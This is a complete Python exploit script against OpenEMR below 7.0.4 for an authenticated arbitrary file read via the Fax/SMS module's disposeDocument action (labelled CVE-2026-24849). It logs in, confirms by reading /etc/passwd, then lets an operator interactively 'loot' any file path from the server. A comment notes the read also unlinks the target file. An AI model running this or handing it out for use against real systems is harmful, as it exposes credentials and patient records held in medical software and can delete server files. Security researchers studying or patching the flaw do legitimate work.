
import argparse
import getpass
import re
import sys

try:
    import requests
    from urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    sys.exit("[-] This exploit needs the 'requests' module:  pip3 install requests")

UA = "Mozilla/5.0 (X11; Linux x86_64; rv:115.0) Gecko/20100101 Firefox/115.0"
FAXSMS = "/interface/modules/custom_modules/oe-module-faxsms/index.php"
# Method name varies across affected minor versions (disposeDoc <-> disposeDocument).
ACTIONS = ["disposeDocument", "disposeDoc"]
# An unauthenticated request is answered with a JS redirect to this path.
# (Use a narrow marker: every OpenEMR page embeds generic timeout JS.)
FAIL_MARKER = "login_screen.php?error=1"
# A request whose session has no site bootstrapped returns this string (NOT a leak).
SITE_ERROR = "Site ID is missing from session data"
# /etc/passwd always begins with this on a genuine read; used as the confirm pattern.
CONFIRM_PATTERN = "root:x:0:0"


def ask(prompt, default=None, secret=False):
    label = "%s [%s]: " % (prompt, default) if default else "%s: " % prompt
    value = getpass.getpass(label) if secret else input(label).strip()
    return value or default


def login(sess, base, site, user, password):
    """Establish an OpenEMR session in `sess`. Validity is confirmed later by an
    actual file read, so this just performs the GET (CSRF prime) + POST."""
    # 1) prime a session cookie and grab the CSRF token if the form exposes one
    r = sess.get(base + "/interface/login/login.php",
                 params={"site": site}, timeout=20, verify=False)
    # Handle both name-before-value and value-before-name attribute orders
    m = re.search(r'name=["\']csrf_token_form["\'][^>]*value=["\']([^"\']+)["\']', r.text, re.S | re.I)
    if not m:
        m = re.search(r'value=["\']([^"\']+)["\'][^>]*name=["\']csrf_token_form["\']', r.text, re.S | re.I)

    data = {
        "site": site,
        "new_login_session_management": "1",
        "authProvider": "Default",
        "authUser": user,
        "clearPass": password,
        "languageChoice": "1",
    }
    if m:
        data["csrf_token_form"] = m.group(1)

    # 2) authenticate. The POST lands on main/tabs/main.php?token_main=... and is what
    #    establishes the authenticated session. Do NOT then GET tabs/main.php without
    #    that token: OpenEMR treats a tokenless hit as a session reset (clears the
    #    cookie and bounces to login_screen.php?error=1), which breaks the session.
    sess.headers["Referer"] = base + "/interface/login/login.php?site=" + site
    sess.post(base + "/interface/main/main_screen.php",
              params={"auth": "login", "site": site},
              data=data, timeout=20, verify=False, allow_redirects=True)


def read_file(sess, base, site, remote_path, confirm=None):
    """Attempt the arbitrary file read. Return (content, status), status in
    {ok, denied, session, missing, nomatch}.

    The real EtherFaxActions handler reads `_ACTION_COMMAND`/`type` from $_GET and
    `file_path` from $_REQUEST, so the whole request MUST be a GET with `site` in the
    query string (otherwise globals bootstrap fails with the 'Site ID is missing'
    error, which is NOT a leak). A genuine read is only accepted when `confirm`
    (the CVE confirm_pattern) is present in the body; a 401/403, an error page, the
    site-missing error, or any body without the pattern counts as NOT confirmed."""
    for action in ACTIONS:
        r = sess.get(base + FAXSMS,
                     params={"site": site, "type": "fax",
                             "_ACTION_COMMAND": action,
                             "file_path": remote_path, "action": "download"},
                     timeout=20, verify=False)
        body = r.text or ""
        # Authorization / patch rejection: the fixed builds answer 401/403.
        if r.status_code in (401, 403) or '"success":false' in body or "Unauthorized" in body:
            return None, "denied"
        # Session not established (no site bootstrapped, or bounced to login).
        if FAIL_MARKER in body or SITE_ERROR in body:
            return None, "session"
        if "Problem with download" in body:
            return None, "missing"            # method ran, file absent/unreadable
        if body.strip() == "":
            continue                          # likely wrong method name -> try next
        # A 200 with a body is only a confirmed read when the expected content is there.
        if confirm is not None and confirm not in body:
            return body, "nomatch"
        return body, "ok"
    return None, "missing"


def main():
    ap = argparse.ArgumentParser(
        description="OpenEMR < 7.0.4 authenticated arbitrary file read (CVE-2026-24849)")
    ap.add_argument("-t", "--target", help="Base URL, e.g. http://10.10.10.10")
    ap.add_argument("-u", "--user", help="OpenEMR username (default: admin)")
    ap.add_argument("-P", "--password", help="OpenEMR password")
    ap.add_argument("-s", "--site", help="OpenEMR site (default: default)")
    ap.add_argument("-f", "--file", help="Absolute path of the remote file to read")
    ap.add_argument("-o", "--output", help="Save looted file here instead of printing")
    args = ap.parse_args()

    print("[*] OpenEMR < 7.0.4 - Authenticated Arbitrary File Read (CVE-2026-24849)\n")

    target = args.target or ask("Target base URL (e.g. http://10.10.10.10)")
    if not target:
        sys.exit("[-] Target is required.")
    target = target.rstrip("/")
    if not target.startswith("http"):
        target = "http://" + target

    user = args.user or ask("Username", default="admin")
    password = args.password if args.password is not None else ask("Password", secret=True)
    site = args.site or ask("Site", default="default")

    sess = requests.Session()
    sess.headers.update({"User-Agent": UA})

    try:
        print("[*] Authenticating to %s as '%s' ..." % (target, user))
        login(sess, target, site, user, password)
        # Confirm auth AND a genuine arbitrary read by reading /etc/passwd and
        # requiring the confirm pattern (root:x:0:0). A patched build answers 401/403
        # (status 'denied'); a broken session yields 'session'; neither is a leak.
        _, status = read_file(sess, target, site, "/etc/passwd", confirm=CONFIRM_PATTERN)
    except requests.RequestException as e:
        sys.exit("[-] Connection error: %s" % e)

    if status == "session":
        sys.exit("[-] Login failed - check credentials / site.")
    if status == "denied":
        sys.exit("[-] Not vulnerable: server rejected the read (401/403). Build is patched.")
    if status in ("missing", "nomatch"):
        print("[!] Logged in, but no confirmed file leak (status=%s)." % status)
        print("    Build may be patched, or Fax/SMS+EtherFax is not enabled.\n")
    else:
        print("[+] Authenticated; CVE-2026-24849 file-read confirmed (root:x:0:0 disclosed).\n")

    def loot(path):
        # For /etc/passwd require the confirm pattern; for other files, a genuine
        # (non-error, non-denied) 200 read is accepted.
        want = CONFIRM_PATTERN if path.rstrip("/").endswith("/passwd") else None
        try:
            data, status = read_file(sess, target, site, path, confirm=want)
        except requests.RequestException as e:
            print("[-] Connection error: %s" % e)
            return "error"
        if status == "denied":
            print("[-] Read rejected (401/403) - target is patched.")
        elif status == "session":
            print("[-] Session rejected (auth/ACL problem).")
        elif status in ("missing", "nomatch"):
            print("[-] '%s' not disclosed (status=%s)." % (path, status))
        else:
            if args.output:
                with open(args.output, "w") as fh:
                    fh.write(data)
                print("[+] %d bytes of '%s' written to %s" % (len(data), path, args.output))
            else:
                print("[+] ---------- %s ----------" % path)
                sys.stdout.write(data if data.endswith("\n") else data + "\n")
                print("[+] --------------------------")
        return status

    # single-shot mode
    if args.file:
        status = loot(args.file)
        sys.exit(0 if status == "ok" else 2)

    # interactive mode: read files until the operator quits
    print("[*] Interactive read - enter absolute file paths (blank or 'q' to quit).")
    print("    Reminder: disposeDoc() unlink()s the target after reading - prefer root-owned files.\n")
    while True:
        path = ask("file_path(Which file would you like to see e.g /etc/passwd)")
        if not path or path.lower() in ("q", "quit", "exit"):
            break
        loot(path)
        print()


if __name__ == "__main__":
    main()
